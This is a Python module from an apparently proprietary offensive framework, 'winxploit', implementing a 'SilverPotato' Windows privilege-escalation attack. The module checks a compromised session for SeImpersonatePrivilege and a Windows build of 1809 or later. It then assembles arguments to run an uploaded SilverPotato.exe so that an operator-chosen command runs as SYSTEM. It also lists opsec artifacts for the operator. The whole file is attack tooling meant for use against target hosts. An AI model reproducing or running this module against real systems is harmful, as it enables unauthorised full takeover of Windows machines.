"""
winxploit.modules.escalation.potato.silver_potato - SilverPotato
=================================================================

Implements the SilverPotato privilege escalation technique which exploits
type 1 NTLM authentication in newer DCOM implementations to achieve
SYSTEM token impersonation.

**Mechanism**: SilverPotato targets a specific flaw in how Windows
handles NTLM type 1 (negotiate) messages during DCOM activation on
newer builds.  By manipulating the DCOM authentication flow, it forces
the SYSTEM service to authenticate with a type 1 NTLM message that can
be relayed for impersonation.

This is a newer variant that extends the Potato family's coverage to
recent Windows builds where earlier DCOM-based techniques (JuicyPotato)
are blocked.

Affected OS: Windows 10 (1809+), Windows 11, Windows Server 2019/2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class SilverPotato(PotatoModuleBase):
    """SilverPotato privilege escalation via DCOM type 1 NTLM
    authentication exploitation.

    Targets newer Windows builds by exploiting a flaw in DCOM NTLM
    type 1 message handling.  Provides an alternative to GodPotato
    and CoercedPotato when those methods are detected or blocked.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/silver_potato"
    description = (
        "SilverPotato -- DCOM type 1 NTLM authentication exploitation "
        "for SYSTEM escalation on newer Windows"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (SilverPotato executable)",
        "DCOM activation and NTLM type 1 manipulation",
    ]
    reliability = Reliability.EXPERIMENTAL
    affected_os = [
        "Windows 10 (1809+)",
        "Windows 11",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "silver_potato"
    variant_binary = "SilverPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="TARGET_SERVICE",
            description="Target DCOM service to trigger authentication",
            option_type=OptionType.STRING,
            required=False,
            default="RPCSS",
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify SeImpersonatePrivilege and check OS build >= 1809."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        try:
            stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if stdout:
                for line in stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build < 17763:  # < 1809
                            return CheckResult.likely_vulnerable(
                                confidence=0.30,
                                details=(
                                    f"OS build {build} is < 1809; "
                                    f"SilverPotato is designed for newer builds.  "
                                    f"Consider JuicyPotato instead."
                                ),
                            )
                        return CheckResult.likely_vulnerable(
                            confidence=0.70,
                            details=(
                                f"OS build {build} is >= 1809; "
                                f"SilverPotato may be applicable."
                            ),
                        )
        except Exception:
            pass

        return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build SilverPotato command-line arguments."""
        command = self.get_option("COMMAND")
        clsid = self.get_option("CLSID")
        target_service = self.get_option("TARGET_SERVICE")

        args = [
            f'-cmd "{command}"',
        ]

        if clsid:
            args.append(f"-c {clsid}")

        if target_service:
            args.append(f"-s {target_service}")

        return " ".join(args)
